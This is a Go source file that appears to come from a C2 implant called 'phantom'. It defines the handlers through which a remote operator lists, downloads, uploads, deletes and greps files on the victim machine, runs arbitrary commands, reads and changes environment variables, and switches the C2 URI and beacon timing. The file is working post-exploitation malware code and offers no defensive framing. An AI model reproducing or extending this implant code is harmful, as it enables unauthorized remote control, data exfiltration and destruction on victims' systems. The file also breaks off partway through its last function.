package handlers


import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"maps"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"time"
	"unicode/utf8"

	"log"

	"github.com/cryptdefender3232/phantom/implant/phantom/handlers/matcher"
	"github.com/cryptdefender3232/phantom/implant/phantom/transports"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"google.golang.org/protobuf/proto"
)

type RPCResponse func([]byte, error)

type RPCHandler func([]byte, RPCResponse)

type KillHandler func([]byte, *transports.Connection) error

type TunnelHandler func(*phantompb.Envelope, *transports.Connection)


func pingHandler(data []byte, resp RPCResponse) {
	ping := &phantompb.Ping{}
	err := proto.Unmarshal(data, ping)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}
	log.Printf("ping id = %d", ping.Nonce)
	data, err = proto.Marshal(ping)
	resp(data, err)
}

func determineDirPathFilter(targetPath string) (string, string) {
	filter := ""

	path := ""

	if targetPath != "." {

		testPath := strings.Replace(targetPath, "\\", "/", -1)
		lastSeparatorOccurrence := strings.LastIndex(testPath, "/")

		if lastSeparatorOccurrence == -1 {
			filter = targetPath
			path = "."
		} else {

			path = targetPath[:lastSeparatorOccurrence+1]
			filter = targetPath[lastSeparatorOccurrence+1:]
		}
	} else {
		path = targetPath
	}

	return path, filter
}

func pathIsDirectory(path string) bool {
	fileInfo, err := os.Stat(path)
	if err != nil {
		return false
	} else {
		return fileInfo.IsDir()
	}
}

func dirListHandler(data []byte, resp RPCResponse) {
	dirListReq := &phantompb.LsReq{}
	err := proto.Unmarshal(data, dirListReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	var targetPath string

	if pathIsDirectory(dirListReq.Path) {
		targetPath = dirListReq.Path + "/"
	} else {
		targetPath = dirListReq.Path
	}

	path, filter := determineDirPathFilter(targetPath)

	dir, rootDirEntry, files, err := getDirList(path)

	timezone, offset := time.Now().Zone()
	dirList := &phantompb.Ls{Path: dir, Timezone: timezone, TimezoneOffset: int32(offset)}
	if err == nil {
		dirList.Exists = true
	} else {
		dirList.Exists = false
		dirList.Response = &commonpb.Response{Err: err.Error()}
	}
	dirList.Files = []*phantompb.FileInfo{}
	var rootDirInfo fs.FileInfo
	if rootDirEntry != nil {
		rootDirInfo, err = rootDirEntry.Info()
	}
	if err == nil && rootDirInfo != nil && filter == "" {
		dirList.Files = append(dirList.Files, &phantompb.FileInfo{
			Name:    ".",
			Size:    rootDirInfo.Size(),
			ModTime: rootDirInfo.ModTime().Unix(),
			Mode:    rootDirInfo.Mode().String(),
			Uid:     getUid(rootDirInfo),
			Gid:     getGid(rootDirInfo),
			IsDir:   rootDirInfo.IsDir(),
		})
	}

	var match bool = false
	var linkPath string = ""

	for _, dirEntry := range files {
		if filter == "" {
			match = true
		} else {
			match, err = matcher.Match(filter, dirEntry.Name())
			if err != nil {
				dirList.Response = &commonpb.Response{Err: err.Error()}
				break
			}
		}

		if match {
			fileInfo, err := dirEntry.Info()
			phantomFileInfo := &phantompb.FileInfo{}
			if err == nil {
				phantomFileInfo.Size = fileInfo.Size()
				phantomFileInfo.ModTime = fileInfo.ModTime().Unix()
				phantomFileInfo.Mode = fileInfo.Mode().String()
				if fileInfo.Mode()&os.ModeSymlink == os.ModeSymlink {
					linkPath, err = filepath.EvalSymlinks(path + dirEntry.Name())
					if err != nil {
						link_str, err := os.Readlink(path + dirEntry.Name())
						if err == nil {
							linkPath = link_str
						} else {
							linkPath = ""
						}
					}
				} else {
					linkPath = ""
				}

				phantomFileInfo.Uid = getUid(fileInfo)
				phantomFileInfo.Gid = getGid(fileInfo)
			}

			phantomFileInfo.Name = dirEntry.Name()
			phantomFileInfo.IsDir = dirEntry.IsDir()
			phantomFileInfo.Link = linkPath

			dirList.Files = append(dirList.Files, phantomFileInfo)
		}
	}

	data, err = proto.Marshal(dirList)
	resp(data, err)
}

func getDirList(target string) (string, fs.DirEntry, []fs.DirEntry, error) {
	dir, err := filepath.Abs(target)
	if err != nil {
		log.Printf("dir list failed to construct path %s", err)
		return "", nil, nil, err
	}
	rootInfo, err := os.Stat(dir)
	if err != nil {
		if os.IsNotExist(err) {
			return dir, nil, []fs.DirEntry{}, errors.New("directory does not exist")
		}
		return dir, nil, []fs.DirEntry{}, err
	}
	files, err := os.ReadDir(dir)
	return dir, fs.FileInfoToDirEntry(rootInfo), files, err
}

func rmHandler(data []byte, resp RPCResponse) {
	rmReq := &phantompb.RmReq{}
	err := proto.Unmarshal(data, rmReq)
	if err != nil {
		log.Printf("error decoding message: %s", err)
		return
	}

	rm := &phantompb.Rm{}
	target, _ := filepath.Abs(rmReq.Path)
	rm.Path = target
	_, err = os.Stat(target)
	if err == nil {
		if (target == "/" || target == "C:\\") && !rmReq.Force {
			err = errors.New("cowardly refusing to remove volume root without force")
		}
	}

	rm.Response = &commonpb.Response{}
	if err == nil {
		if rmReq.Recursive {
			err = os.RemoveAll(target)
			if err != nil {
				rm.Response.Err = err.Error()
			}
		} else {
			err = os.Remove(target)
			if err != nil {
				rm.Response.Err = err.Error()
			}
		}
	} else {
		rm.Response.Err = err.Error()
	}

	data, err = proto.Marshal(rm)
	resp(data, err)
}

func mvHandler(data []byte, resp RPCResponse) {
	mvReq := &phantompb.MvReq{}
	err := proto.Unmarshal(data, mvReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	move := &phantompb.Mv{}
	err = os.Rename(mvReq.Src, mvReq.Dst)
	if err != nil {
		move.Response = &commonpb.Response{
			Err: err.Error(),
		}
	}

	data, err = proto.Marshal(move)
	resp(data, err)
}

func cpHandler(data []byte, resp RPCResponse) {
	cpReq := &phantompb.CpReq{}
	err := proto.Unmarshal(data, cpReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	copy := &phantompb.Cp{
		Src: cpReq.Src,
		Dst: cpReq.Dst,
	}

	srcFile, err := os.Open(cpReq.Src)
	if err != nil {
		log.Printf("failed to open source file: %v", err)

		copy.Response = &commonpb.Response{Err: err.Error()}
		data, err = proto.Marshal(copy)
		resp(data, err)
		return
	}
	defer srcFile.Close()

	dstFile, err := os.Create(cpReq.Dst)
	if err != nil {
		log.Printf("failed to open destination file: %v", err)

		copy.Response = &commonpb.Response{Err: err.Error()}
		data, err = proto.Marshal(copy)
		resp(data, err)
		return
	}
	defer dstFile.Close()

	bytesWritten, err := io.Copy(dstFile, srcFile)
	if err != nil {
		log.Printf("failed to copy bytes to destination file: %v", err)

		copy.Response = &commonpb.Response{Err: err.Error()}
		data, err = proto.Marshal(copy)
		resp(data, err)
		return
	}

	err = dstFile.Sync()
	if err != nil {
		log.Printf("failed to sync destination file: %v", err)

		copy.Response = &commonpb.Response{Err: err.Error()}
		data, err = proto.Marshal(copy)
		resp(data, err)
		return
	}

	copy.BytesWritten = bytesWritten
	data, err = proto.Marshal(copy)
	resp(data, err)
}

func mkdirHandler(data []byte, resp RPCResponse) {
	mkdirReq := &phantompb.MkdirReq{}
	err := proto.Unmarshal(data, mkdirReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	mkdir := &phantompb.Mkdir{}
	target, _ := filepath.Abs(mkdirReq.Path)
	mkdir.Path = target

	err = os.MkdirAll(target, 0700)
	if err != nil {
		mkdir.Response = &commonpb.Response{
			Err: err.Error(),
		}
	}
	data, err = proto.Marshal(mkdir)
	resp(data, err)
}

func cdHandler(data []byte, resp RPCResponse) {
	cdReq := &phantompb.CdReq{}
	err := proto.Unmarshal(data, cdReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		resp([]byte{}, err)
		return
	}

	os.Chdir(cdReq.Path)
	dir, err := os.Getwd()
	pwd := &phantompb.Pwd{Path: dir}
	if err != nil {
		resp([]byte{}, err)
		return
	}

	log.Printf("cd '%s' -> %s", cdReq.Path, dir)

	data, err = proto.Marshal(pwd)
	resp(data, err)
}

func pwdHandler(data []byte, resp RPCResponse) {
	pwdReq := &phantompb.PwdReq{}
	err := proto.Unmarshal(data, pwdReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		resp([]byte{}, err)
		return
	}

	dir, err := os.Getwd()
	pwd := &phantompb.Pwd{Path: dir}
	if err != nil {
		pwd.Response = &commonpb.Response{
			Err: err.Error(),
		}
	}

	data, err = proto.Marshal(pwd)
	resp(data, err)
}

func readSingleFile(path string, maxBytes, maxLines int64) ([]byte, error) {
	fileHandle, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer fileHandle.Close()


	if maxBytes < 0 {
		_, err = fileHandle.Seek(maxBytes, io.SeekEnd)
		if err != nil {
			return nil, err
		}
	}

	reader := bufio.NewReader(fileHandle)
	lines := []string{}
	var bytesRead int64 = 0

	for {
		line, err := reader.ReadBytes('\n')
		if err != nil && err != io.EOF {
			return nil, err
		}

		if maxBytes > 0 && bytesRead+int64(len(line)) > maxBytes {
			remainingBytes := maxBytes - bytesRead
			line = line[:remainingBytes]
		}

		lines = append(lines, string(line))
		bytesRead += int64(len(line))

		if err == io.EOF {
			break
		}

		if maxBytes > 0 && bytesRead >= maxBytes {
			break
		}
	}

	if maxLines < 0 {
		startIndex := int64(len(lines)) + maxLines
		if startIndex < 0 {
			startIndex = 0
		}
		lines = lines[startIndex:]
	} else if maxLines > 0 && int64(len(lines)) > maxLines {
		lines = lines[:maxLines]
	}

	combinedFileData := strings.Join(lines, "")
	return []byte(combinedFileData), nil
}

func readMultipleFiles(path string, filter string, recurse bool) *phantompb.Download {
	var downloadData bytes.Buffer
	var downloadResponse *phantompb.Download = &phantompb.Download{
		Path:            path + filter,
		Exists:          true,
		IsDir:           true,
		ReadFiles:       0,
		UnreadableFiles: 1,
	}

	readFiles, unreadableFiles, err := compressDir(path, filter, recurse, &downloadData)
	log.Printf("error creating the archive: %v", err)

	downloadResponse.ReadFiles = int32(readFiles)
	downloadResponse.UnreadableFiles = int32(unreadableFiles)
	if err != nil {
		downloadResponse.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
		return downloadResponse
	}
	gzipData := bytes.NewBuffer([]byte{})
	gzipWrite(gzipData, downloadData.Bytes())
	downloadResponse.Data = gzipData.Bytes()
	downloadResponse.Encoder = "gzip"
	downloadResponse.Response = &commonpb.Response{}

	return downloadResponse
}

func prepareDownload(path string, filter string, recurse bool, restrictedToFiles bool, maxBytes int64, maxLines int64) *phantompb.Download {
	var err error
	var downloadResponse *phantompb.Download = &phantompb.Download{
		Path:            path + filter,
		Exists:          false,
		IsDir:           false,
		ReadFiles:       0,
		UnreadableFiles: 1,
		Response:        &commonpb.Response{},
	}

	matches, err := filepath.Glob(path + filter)
	if err != nil {
		downloadResponse.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
		return downloadResponse
	}

	if len(matches) == 0 {
		downloadResponse.Response = &commonpb.Response{
			Err: "no files match pattern",
		}
		return downloadResponse
	} else if len(matches) == 1 {
		fileInfo, err := os.Stat(matches[0])
		if err != nil {
			downloadResponse.Response = &commonpb.Response{
				Err: fmt.Sprintf("%v", err),
			}
			return downloadResponse
		}

		if !fileInfo.IsDir() {
			fileData, err := readSingleFile(matches[0], maxBytes, maxLines)
			log.Printf("error while preparing download for %s: %v", matches[0], err)
			if err != nil {
				downloadResponse.Response = &commonpb.Response{
					Err: fmt.Sprintf("%v", err),
				}
				return downloadResponse
			}
			gzipData := bytes.NewBuffer([]byte{})
			gzipWrite(gzipData, fileData)
			downloadResponse.Path = matches[0]
			downloadResponse.Data = gzipData.Bytes()
			downloadResponse.Encoder = "gzip"
			downloadResponse.Exists = true
			downloadResponse.ReadFiles = 1
			downloadResponse.UnreadableFiles = 0

			return downloadResponse
		} else {
			if restrictedToFiles {
				downloadResponse.Response = &commonpb.Response{
					Err: "multiple files match pattern, command is restricted to one file",
				}
				return downloadResponse
			}
			downloadResponse = readMultipleFiles(path, filter, recurse)
			return downloadResponse
		}
	}

	if restrictedToFiles {
		downloadResponse.Response = &commonpb.Response{
			Err: "multiple files match pattern, command is restricted to one file",
		}
		return downloadResponse
	}
	downloadResponse = readMultipleFiles(path, filter, recurse)
	return downloadResponse
}

func downloadHandler(data []byte, resp RPCResponse) {
	var download *phantompb.Download

	downloadReq := &phantompb.DownloadReq{}
	err := proto.Unmarshal(data, downloadReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		resp([]byte{}, err)
		return
	}
	target, _ := filepath.Abs(downloadReq.Path)

	if pathIsDirectory(target) {
		target += string(os.PathSeparator)
		if downloadReq.RestrictedToFile {
			err = fmt.Errorf("cannot complete command because target %s is a directory", target)
			log.Printf("error completing download command: %v", err)
			download = &phantompb.Download{Path: target, Exists: false, ReadFiles: 0, UnreadableFiles: 0}
			download.Response = &commonpb.Response{
				Err: fmt.Sprintf("%v", err),
			}

			data, _ = proto.Marshal(download)
			resp(data, err)
			return
		}
	}

	path, filter := determineDirPathFilter(target)

	download = prepareDownload(path, filter, downloadReq.Recurse, downloadReq.RestrictedToFile, downloadReq.MaxBytes, downloadReq.MaxLines)

	data, _ = proto.Marshal(download)
	resp(data, err)
}

func searchFileForPattern(searchPath string, searchPattern *regexp.Regexp, linesBeforeCount int, linesAfterCount int) ([]*phantompb.GrepResult, bool, error) {
	var results []*phantompb.GrepResult

	fileHandle, err := os.Open(searchPath)
	if err != nil {
		return nil, false, err
	}
	defer fileHandle.Close()

	fileScanner := bufio.NewScanner(fileHandle)
	var linePosition int64 = 1
	var linesBefore []string
	var linesAfter []string
	var linePositionsAfter []int64
	var resultIndex int = 0
	binaryFile := false
	textLine := false

	for fileScanner.Scan() {
		line := fileScanner.Text()
		textLine = utf8.ValidString(line)
		if !textLine {
			binaryFile = true
			linesBeforeCount = 0
			linesAfterCount = 0
		}

		if linesBeforeCount > 0 && !binaryFile {
			linesBefore = append(linesBefore, line)
			if len(linesBefore) > int(linesBeforeCount)+1 {
				linesBefore = linesBefore[1:]
			}
		}

		if linesAfterCount > 0 && len(linePositionsAfter) > 0 && !binaryFile {
			if linePosition <= linePositionsAfter[0] {
				linesAfter = append(linesAfter, line)
				if len(linesAfter) > linesAfterCount {
					linesAfter = linesAfter[1:]
				}
			} else {
				results[resultIndex].LinesAfter = make([]string, len(linesAfter))
				copy(results[resultIndex].LinesAfter, linesAfter)
				if len(linePositionsAfter) > 1 {
					linesAfter = linesAfter[linePositionsAfter[1]-linePositionsAfter[0]:]
				} else {
					linesAfter = linesAfter[1:]
				}
				linePositionsAfter = linePositionsAfter[1:]
				resultIndex += 1
				linesAfter = append(linesAfter, line)
			}
		}

		if matches := searchPattern.FindAllStringIndex(line, -1); matches != nil {
			if !textLine {
				results = append(results, &phantompb.GrepResult{LineNumber: linePosition})
			} else {
				var positions []*phantompb.GrepLinePosition
				for _, match := range matches {
					positions = append(positions, &phantompb.GrepLinePosition{Start: int32(match[0]), End: int32(match[1])})
				}
				if linesBeforeCount > 0 && len(linesBefore) > 0 {
					results = append(results, &phantompb.GrepResult{LineNumber: linePosition, Positions: positions, Line: line, LinesBefore: linesBefore[:len(linesBefore)-1]})
				} else {
					results = append(results, &phantompb.GrepResult{LineNumber: linePosition, Positions: positions, Line: line, LinesBefore: []string{}})
				}
				if linesAfterCount > 0 {
					linePositionsAfter = append(linePositionsAfter, linePosition+int64(linesAfterCount))
				}
			}
		}
		linePosition += 1
	}

	if linesAfterCount > 0 && len(linePositionsAfter) > 0 && !binaryFile {
		for idx, afterLinePosition := range linePositionsAfter {
			sliceStopPosition := len(linesAfter)
			if len(linesAfter) >= linesAfterCount {
				sliceStopPosition = linesAfterCount
			}
			results[resultIndex].LinesAfter = make([]string, len(linesAfter[:sliceStopPosition]))
			copy(results[resultIndex].LinesAfter, linesAfter[:sliceStopPosition])
			if idx != len(linePositionsAfter)-1 {
				nextPosition := linePositionsAfter[idx+1]
				linesAfter = linesAfter[nextPosition-afterLinePosition:]
			}
			resultIndex += 1
		}
	}

	return results, binaryFile, nil
}

func searchPathForPattern(searchPath string, filter string, searchPattern *regexp.Regexp, recursive bool, linesBefore int, linesAfter int) (map[string]*phantompb.GrepResultsForFile, error) {
	var results map[string]*phantompb.GrepResultsForFile = make(map[string]*phantompb.GrepResultsForFile)

	fileList, err := buildFileList(searchPath, filter, recursive)
	if err != nil {
		return nil, err
	}

	for _, file := range fileList {
		fi, err := os.Stat(file)
		if err != nil {
			continue
		}

		if fi.Mode()&os.ModeSymlink == os.ModeSymlink {
			file, err = filepath.EvalSymlinks(file)
			if err != nil {
				continue
			}
		}

		fileResults, binaryFile, err := searchFileForPattern(file, searchPattern, linesBefore, linesAfter)

		if err != nil {
			result := &phantompb.GrepResult{LineNumber: -1, Positions: nil, Line: err.Error()}
			results[file] = &phantompb.GrepResultsForFile{FileResults: []*phantompb.GrepResult{result}, IsBinary: binaryFile}
			continue
		} else {
			results[file] = &phantompb.GrepResultsForFile{FileResults: fileResults, IsBinary: binaryFile}
		}
	}

	return results, nil
}

func performGrep(searchPath string, searchPattern *regexp.Regexp, recursive bool, linesBefore int, linesAfter int) (map[string]*phantompb.GrepResultsForFile, error) {
	var results map[string]*phantompb.GrepResultsForFile

	target, _ := filepath.Abs(searchPath)

	fileInfo, err := os.Stat(target)
	if err == nil && !fileInfo.IsDir() {
		result, binaryFile, err := searchFileForPattern(target, searchPattern, linesBefore, linesAfter)
		if err != nil {
			return nil, err
		}
		results = make(map[string]*phantompb.GrepResultsForFile)
		results[target] = &phantompb.GrepResultsForFile{FileResults: result, IsBinary: binaryFile}
		return results, nil
	} else if err == nil && fileInfo.IsDir() {
		if fileInfo.IsDir() {
			target += "/"
		}
	}

	path, filter := determineDirPathFilter(target)

	results, err = searchPathForPattern(path, filter, searchPattern, recursive, linesBefore, linesAfter)

	return results, err
}

func grepHandler(data []byte, resp RPCResponse) {
	grepReq := &phantompb.GrepReq{}
	err := proto.Unmarshal(data, grepReq)

	if err != nil {
		log.Printf("error decoding message: %v", err)
		resp([]byte{}, err)
		return
	}

	grep := &phantompb.Grep{Results: nil}

	searchRegex, err := regexp.Compile(grepReq.SearchPattern)
	if err != nil {
		log.Printf("error getting parsing the search pattern: %v", err)
		grep.Response = &commonpb.Response{
			Err: fmt.Sprintf("There was a problem with the supplied search pattern: %v", err),
		}

		data, _ = proto.Marshal(grep)
		resp(data, err)
		return
	}

	grep.Results, err = performGrep(grepReq.Path, searchRegex, grepReq.Recursive, int(grepReq.LinesBefore), int(grepReq.LinesAfter))
	grep.SearchPathAbsolute, _ = filepath.Abs(grepReq.Path)
	if err == nil {
		grep.Response = &commonpb.Response{}
	} else {
		grep.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
	}

	data, _ = proto.Marshal(grep)
	resp(data, err)
}

func extractFiles(data []byte, path string, overwrite bool) (int, int, error) {
	reader := tar.NewReader(bytes.NewReader(data))
	filesSkipped := 0
	filesWritten := 0

	for {
		header, err := reader.Next()
		switch {
		case err == io.EOF:
			return filesWritten, filesSkipped, nil
		case err != nil:
			return filesWritten, filesSkipped, err
		case header == nil:
			continue
		}
		fileName := filepath.Join(path, header.Name)
		if !strings.HasPrefix(fileName, filepath.Clean(path)+string(os.PathSeparator)) {
			continue
		}

		_, err = os.Stat(fileName)

		switch header.Typeflag {
		case tar.TypeDir:
			if err != nil {
				if err := os.MkdirAll(fileName, 0750); err != nil {
					return filesWritten, filesSkipped, err
				}
			}
		case tar.TypeReg:
			if err == nil {
				if !overwrite {
					filesSkipped += 1
					continue
				}
			}

			destinationDir := filepath.Dir(fileName)
			if _, err = os.Stat(destinationDir); errors.Is(err, fs.ErrNotExist) {
				if err = os.MkdirAll(destinationDir, 0750); err != nil {
					return filesWritten, filesSkipped, err
				}
			}
			file, err := os.OpenFile(fileName, os.O_CREATE|os.O_RDWR, os.FileMode(header.Mode))
			if err != nil {
				file.Close()
				return filesWritten, filesSkipped, err
			}

			if _, err := io.Copy(file, reader); err != nil {
				file.Close()
				return filesWritten, filesSkipped, err
			}
			file.Close()
			filesWritten += 1
		}
	}
}

func uploadHandler(data []byte, resp RPCResponse) {
	uploadReq := &phantompb.UploadReq{}
	err := proto.Unmarshal(data, uploadReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		resp([]byte{}, err)
		return
	}

	uploadPath, err := filepath.Abs(uploadReq.Path)
	if err != nil {
		log.Printf("upload path error: %v", err)
		resp([]byte{}, err)
		return
	}

	upload := &phantompb.Upload{Path: uploadPath}
	uploadPathInfo, err := os.Stat(uploadPath)
	if err != nil {
		if !errors.Is(err, fs.ErrNotExist) {
			upload.Response = &commonpb.Response{
				Err: fmt.Sprintf("%v", err),
			}
		} else if errors.Is(err, fs.ErrNotExist) {
			if uploadReq.IsDirectory {
				err = os.MkdirAll(uploadPath, 0750)
				if err != nil && !errors.Is(err, fs.ErrExist) {
					upload.Response = &commonpb.Response{
						Err: fmt.Sprintf("%v", err),
					}
				}
			} else {
				err = nil
			}
		}
	} else if uploadPathInfo.IsDir() {
		if !strings.HasSuffix(uploadPath, string(os.PathSeparator)) {
			uploadPath += string(os.PathSeparator)
			upload.Path = uploadPath
		}
		if !uploadReq.IsDirectory {
			uploadPath += uploadReq.FileName
			uploadPathInfo, err = os.Stat(uploadPath)
			upload.Path = uploadPath
			if err != nil && errors.Is(err, fs.ErrNotExist) {
				err = nil
			}
		}
	}

	if uploadPathInfo != nil && !uploadPathInfo.IsDir() && !uploadReq.Overwrite {
		err = fmt.Errorf("%s exists, but the overwrite flag was not set", uploadPath)
		upload.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
	}

	if err != nil {
		data, _ = proto.Marshal(upload)
		resp(data, err)
		return
	}

	var uploadData []byte

	if uploadReq.Encoder == "gzip" {
		uploadData, err = gzipRead(uploadReq.Data)
	} else {
		uploadData = uploadReq.Data
	}
	if err != nil {
		upload.Response = &commonpb.Response{
			Err: fmt.Sprintf("%v", err),
		}
	} else {
		if uploadReq.IsDirectory {
			filesWritten, filesSkipped, err := extractFiles(uploadData, uploadPath, uploadReq.Overwrite)
			if err != nil {
				writtenQualifer := "s"
				if filesWritten == 1 {
					writtenQualifer = ""
				}
				skippedQualifier := "s"
				if filesSkipped == 1 {
					skippedQualifier = ""
				}
				upload.Response = &commonpb.Response{
					Err: fmt.Sprintf("%d file%s written, %d file%s skipped: %v", filesWritten, writtenQualifer, filesSkipped, skippedQualifier, err),
				}
				upload.WrittenFiles = int32(filesWritten)
				upload.UnwriteableFiles = int32(filesSkipped)
			}
			upload.WrittenFiles = int32(filesWritten)
			upload.UnwriteableFiles = int32(filesSkipped)
		} else {
			f, err := os.Create(uploadPath)
			if err != nil {
				upload.Response = &commonpb.Response{
					Err: fmt.Sprintf("%v", err),
				}
				upload.UnwriteableFiles = 1
				upload.WrittenFiles = 0
			} else {
				f.Write(uploadData)
				f.Close()
				upload.WrittenFiles = 1
				upload.UnwriteableFiles = 0
			}
		}
	}

	data, _ = proto.Marshal(upload)
	resp(data, err)
}

func executeHandler(data []byte, resp RPCResponse) {
	var (
		err       error
		stdErr    io.Writer
		stdOut    io.Writer
		errWriter *bufio.Writer
		outWriter *bufio.Writer
	)
	execReq := &phantompb.ExecuteReq{}
	err = proto.Unmarshal(data, execReq)
	if err != nil {
		log.Printf("error decoding message: %v", err)
		return
	}

	execResp := &phantompb.Execute{}
	exePath, err := expandPath(execReq.Path)
	if err != nil {
		execResp.Response = &commonpb.Response{
			Err: fmt.Sprintf("%s", err),
		}
		proto.Marshal(execResp)
		resp(data, err)
		return
	}
	cmd := exec.Command(exePath, execReq.Args...)
	if execReq.EnvInheritance || len(execReq.Env) > 0 {
		envVars := make(map[string]string)
		if execReq.EnvInheritance {
			for _, entry := range os.Environ() {
				parts := strings.SplitN(entry, "=", 2)
				if len(parts) == 2 {
					envVars[parts[0]] = parts[1]
				} else if len(parts) == 1 {
					envVars[parts[0]] = ""
				}
			}
		}
		maps.Copy(envVars, execReq.Env)
		keys := make([]string, 0, len(envVars))
		for key := range envVars {
			keys = append(keys, key)
		}
		sort.Strings(keys)
		cmd.Env = make([]string, 0, len(envVars))
		for _, key := range keys {
			cmd.Env = append(cmd.Env, fmt.Sprintf("%s=%s", key, envVars[key]))
		}
	}

	if execReq.Output && !execReq.Background {
		stdOutBuff := new(bytes.Buffer)
		stdErrBuff := new(bytes.Buffer)
		stdErr = stdErrBuff
		stdOut = stdOutBuff
		if execReq.Stderr != "" {
			stdErrFile, err := os.Create(execReq.Stderr)
			if err != nil {
				execResp.Response = &commonpb.Response{
					Err: fmt.Sprintf("%s", err),
				}
				proto.Marshal(execResp)
				resp(data, err)
				return
			}
			defer stdErrFile.Close()
			errWriter = bufio.NewWriter(stdErrFile)
			stdErr = io.MultiWriter(errWriter, stdErrBuff)
		}
		if execReq.Stdout != "" {
			stdOutFile, err := os.Create(execReq.Stdout)
			if err != nil {
				execResp.Response = &commonpb.Response{
					Err: fmt.Sprintf("%s", err),
				}
				proto.Marshal(execResp)
				resp(data, err)
				return
			}
			defer stdOutFile.Close()
			outWriter = bufio.NewWriter(stdOutFile)
			stdOut = io.MultiWriter(outWriter, stdOutBuff)
		}
		cmd.Stdout = stdOut
		cmd.Stderr = stdErr
		err := cmd.Run()
		log.Printf("Exec (%v): %s", err, string(stdOutBuff.String()))
		if err != nil {
			if exiterr, ok := err.(*exec.ExitError); ok {
				execResp.Status = uint32(exiterr.ExitCode())
			} else {
				execResp.Response = &commonpb.Response{
					Err: fmt.Sprintf("%s", err),
				}
			}
		}
		if errWriter != nil {
			errWriter.Flush()
		}
		if outWriter != nil {
			outWriter.Flush()
		}
		execResp.Stderr = stdErrBuff.Bytes()
		execResp.Stdout = stdOutBuff.Bytes()
		if cmd.Process != nil {
			execResp.Pid = uint32(cmd.Process.Pid)
		}
	} else {
		pid, startErr := startExecuteChild(cmd, execReq.Background, exePath, execReq.Args, execReq.Stdout, execReq.Stderr)
		if startErr != nil {
			execResp.Response = &commonpb.Response{
				Err: fmt.Sprintf("%s", startErr),
			}
		}
		if pid != 0 {
			execResp.Pid = uint32(pid)
		}
	}
	data, err = proto.Marshal(execResp)
	resp(data, err)
}

func getEnvHandler(data []byte, resp RPCResponse) {
	envReq := &phantompb.EnvReq{}
	err := proto.Unmarshal(data, envReq)
	if err != nil {
		log.Printf("error decoding message: %v\n", err)
		return
	}
	variables := os.Environ()
	var envVars []*commonpb.EnvVar
	envInfo := phantompb.EnvInfo{}
	if envReq.Name != "" {
		envVars = make([]*commonpb.EnvVar, 1)
		envVars[0] = &commonpb.EnvVar{
			Key:   envReq.Name,
			Value: os.Getenv(envReq.Name),
		}
	} else {
		envVars = make([]*commonpb.EnvVar, len(variables))
		for i, e := range variables {
			pair := strings.SplitN(e, "=", 2)
			envVars[i] = &commonpb.EnvVar{
				Key:   pair[0],
				Value: pair[1],
			}
		}
	}
	envInfo.Variables = envVars
	data, err = proto.Marshal(&envInfo)
	resp(data, err)
}

func setEnvHandler(data []byte, resp RPCResponse) {
	envReq := &phantompb.SetEnvReq{}
	err := proto.Unmarshal(data, envReq)
	if err != nil {
		log.Printf("error decoding message: %v\n", err)
		return
	}

	err = os.Setenv(envReq.Variable.Key, envReq.Variable.Value)
	setEnvResp := &phantompb.SetEnv{
		Response: &commonpb.Response{},
	}
	if err != nil {
		setEnvResp.Response.Err = err.Error()
	}
	data, err = proto.Marshal(setEnvResp)
	resp(data, err)
}

func unsetEnvHandler(data []byte, resp RPCResponse) {
	unsetEnvReq := &phantompb.UnsetEnvReq{}
	err := proto.Unmarshal(data, unsetEnvReq)
	if err != nil {
		log.Printf("error decoding message: %v\n", err)
		return
	}

	err = os.Unsetenv(unsetEnvReq.Name)
	unsetEnvResp := &phantompb.UnsetEnv{
		Response: &commonpb.Response{},
	}
	if err != nil {
		unsetEnvResp.Response.Err = err.Error()
	}
	data, err = proto.Marshal(unsetEnvResp)
	resp(data, err)
}

func reconfigureHandler(data []byte, resp RPCResponse) {
	reconfigReq := &phantompb.ReconfigureReq{}
	err := proto.Unmarshal(data, reconfigReq)
	if err != nil {
		log.Printf("error decoding message: %v\n", err)
		return
	}
	if reconfigReq.ReconnectInterval != 0 {
		transports.SetReconnectInterval(reconfigReq.ReconnectInterval)
	}

	if reconfigReq.BeaconInterval != 0 {
		transports.SetInterval(reconfigReq.BeaconInterval)
	}
	if reconfigReq.BeaconJitter != 0 {
		transports.SetJitter(reconfigReq.BeaconJitter)
	}
	if reconfigReq.C2URI != "" {
		log.Printf("[*] Received new C2 URI: %s", reconfigReq.C2URI)
		transports.SetC2URI(reconfigReq.C2URI)
	}

	reconfigResp := &phantompb.Reconfigure{}
	data, err = proto.Marshal(reconfigResp)
	resp(data, err)
}


func gzipWrite(w io.Writer, data []byte) error {
	gw, err := gzip.NewWriterLevel(w, gzip.BestSpeed)
	if err != nil {
		return err
	}
	defer gw.Close()
	gw.Write(data)
	return err
}

func gzipRead(data []byte) ([]byte, error) {
	reader, err := gzip.NewReader(bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	var buf bytes.Buffer
	_, err = buf.ReadFrom(reader)
	if err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func standarizeArchiveFileName(path string) string {
	var standardFilePath string = strings.ReplaceAll(path, "\\", "/")

	if strings.HasPrefix(standardFilePath, "//") {
		return standardFilePath[2:]
	} else {
		pathParts := strings.SplitN(standardFilePath, "/", 2)
		if len(pathParts) < 2 {
			return standardFilePath
		}

		basePath := pathParts[0]
		fileRelPath := pathParts[1]

		if basePath == "" {
			return fileRelPath
		} else {
			basePath = strings.ReplaceAll(basePath, ":", "")
			basePath = strings.ToLower(basePath)
			return basePath + "/" + fileRelPath
		}
	}
